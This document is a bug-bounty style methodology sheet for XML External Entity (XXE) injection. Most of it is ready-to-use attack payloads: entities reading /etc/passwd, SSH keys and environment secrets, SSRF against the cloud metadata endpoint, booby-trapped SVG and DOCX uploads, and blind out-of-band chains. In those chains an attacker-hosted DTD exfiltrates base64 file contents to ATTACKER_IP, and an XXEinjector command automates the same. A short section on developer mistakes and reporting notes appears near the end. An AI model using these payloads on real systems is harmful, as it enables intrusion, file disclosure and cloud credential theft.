# XXE — XML External Entity Injection

## Overview
XXE occurs when XML input containing a reference to an external entity is processed by a weakly configured XML parser, allowing file disclosure, SSRF, or out-of-band data exfiltration.

---

## Why It Happens
- XML parsers have external entity processing enabled by default in many languages
- Developers don't explicitly disable `FEATURE_EXTERNAL_GENERAL_ENTITIES`
- Content-Type switching (JSON → XML) not anticipated
- SVG and Office document parsers process XML without restrictions

---

## Testing Mindset
- Any XML parsing endpoint is a candidate, including hidden ones
- Content-Type: `application/json` can sometimes be switched to `application/xml`
- SVG upload and DOCX/XLSX upload are consistent XXE vectors
- Blind XXE (no direct response) requires OOB exfiltration — always test both
- CDATA wrapping is needed for files with XML-special characters

---

## Where To Test
- SOAP endpoints
- REST APIs accepting XML (`Content-Type: application/xml`)
- SVG file uploads
- Office file uploads (DOCX, XLSX, PPTX — all ZIP + XML)
- PDF generation with XML data input
- RSS/Atom feed parsers
- Config file imports (XML format)
- Data import/export (XML-based)
- Any endpoint accepting `<?xml` in the body

---

## Testing Methodology

### Step 1 — Identify XML Processing
- Look for `<?xml` in request bodies
- Try changing `Content-Type: application/json` to `application/xml` and reformatting the body
- Check file upload endpoints for SVG, DOCX, XLSX, ODT acceptance

### Step 2 — Basic In-Band XXE
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root><data>&xxe;</data></root>
```
- Replace the element that gets reflected in the response with `&xxe;`
- Try `file:///etc/hostname`, `file:///etc/hosts`, `file:///proc/self/environ`

### Step 3 — XXE to SSRF
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<root><data>&xxe;</data></root>
```

### Step 4 — XInclude (when DOCTYPE is blocked)
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

### Step 5 — XXE via SVG File Upload
Create `evil.svg`:
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```
Upload and view — if rendered, file contents appear in SVG text.

### Step 6 — XXE via DOCX/XLSX
- Unzip the `.docx` file
- Edit `word/document.xml` to inject XXE payload
- Rezip and upload
```bash
cp file.docx evil.docx
unzip evil.docx -d evil_dir
# Edit evil_dir/word/document.xml — add DOCTYPE + entity
cd evil_dir && zip -r ../evil.docx .
```

### Step 7 — Blind XXE with OOB Exfiltration

**On attacker server — `xxe.dtd`:**
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER_IP:8000/?data=%file;'>">
%oob;
%exfil;
```

**Payload in request:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % remote SYSTEM "http://ATTACKER_IP:8000/xxe.dtd">
  %remote;
]>
<root><data>test</data></root>
```

**Receive data:**
```bash
python3 -m http.server 8000
# Incoming request: GET /?data=<base64>
echo "<base64>" | base64 -d
```

### Step 8 — Error-Based XXE (when OOB is blocked)
```xml
<!-- xxe.dtd on attacker server -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```

```xml
<!-- Request payload -->
<!DOCTYPE foo [
  <!ENTITY % remote SYSTEM "http://ATTACKER_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
<root/>
```
File contents appear in the error message.

### Step 9 — CDATA Bypass (for files with XML special characters)
```xml
<!-- xxe.dtd -->
<!ENTITY % begin "<![CDATA[">
<!ENTITY % file SYSTEM "file:///var/www/html/config.php">
<!ENTITY % end "]]>">
<!ENTITY % joined "%begin;%file;%end;">
```

```xml
<!DOCTYPE foo [
  <!ENTITY % remote SYSTEM "http://ATTACKER_IP:8000/xxe.dtd">
  %remote;
]>
<root><data>&joined;</data></root>
```

---

## Practical Test Cases

- `file:///etc/passwd` — confirm file read
- `file:///etc/hostname` — quick confirmation
- `file:///proc/self/environ` — environment variables (may contain secrets)
- `file:///proc/self/cmdline` — running process command
- `file:///var/www/html/index.php` — source code disclosure
- `file:///home/appuser/.ssh/id_rsa` — SSH key
- `http://169.254.169.254/latest/meta-data/` — cloud SSRF
- `http://COLLABORATOR/` — confirm blind SSRF with OOB
- XInclude on endpoints that don't allow DOCTYPE
- SVG upload with entity pointing to `/etc/passwd`
- Switch `application/json` to `application/xml` and test entity processing

---

## Burp Suite Testing

- **Scanner**: detects XXE automatically with Collaborator
- **Repeater**: manually test all XXE variants
- **Collaborator**: confirm blind XXE via OOB HTTP/DNS callback
- **Content-Type converter** (Burp extension): auto-converts JSON bodies to XML for testing

---

## Automation Ideas

- `XXEinjector` — automated OOB XXE exploitation:
  ```bash
  ruby XXEinjector.rb --host=ATTACKER_IP --httpport=8000 \
    --file=/tmp/req.txt --path=/etc/passwd --oob=http --phpfilter
  ```
- Burp active scanner with Collaborator configured
- `interactsh` as OOB listener

---

## Common Developer Mistakes

- Not calling `parser.setFeature("http://xml.org/sax/features/external-general-entities", false)`
- Using old library versions with entity processing on by default
- Allowing SVG uploads without sanitization
- Parsing XML in DOCX/XLSX import without disabling external entities
- Not sanitizing XML input before passing to a PDF/report generator

---

## Real Bug Bounty Scenarios

- **SVG avatar XXE**: profile picture upload accepting SVG — `file:///etc/passwd` read, disclosed in rendered image
- **DOCX import XXE**: "import resume" feature processes DOCX XML — injected entity exfiltrates `/etc/hostname` via OOB
- **JSON→XML content-type switch**: API endpoint accepts both; switching to XML enables entity processing — blind SSRF confirmed via Collaborator
- **PDF generator XXE**: HTML-to-PDF converts SVG embedded in HTML — XXE reads server files, embedded in generated PDF

---

## Chaining Opportunities

- **XXE → SSRF**: use external entity to probe internal services
- **XXE → RCE**: via `expect://` wrapper (PHP, rare)
- **XXE → Cloud Credentials**: `SYSTEM "http://169.254.169.254/"` in AWS/GCP environments
- **XXE + Blind OOB → Full File Disclosure**: exfiltrate source code, credentials

---

## Reporting Notes

- **Impact**: file disclosure, SSRF, potential cloud credential theft
- **Evidence**: response containing file contents, or Collaborator OOB proof for blind XXE
- **PoC**: exact XML payload + modified request; include decoded file contents

---

## References

- [PortSwigger XXE](https://portswigger.net/web-security/xxe)
- [XXEinjector](https://github.com/enjoiz/XXEinjector)
- [PayloadsAllTheThings XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
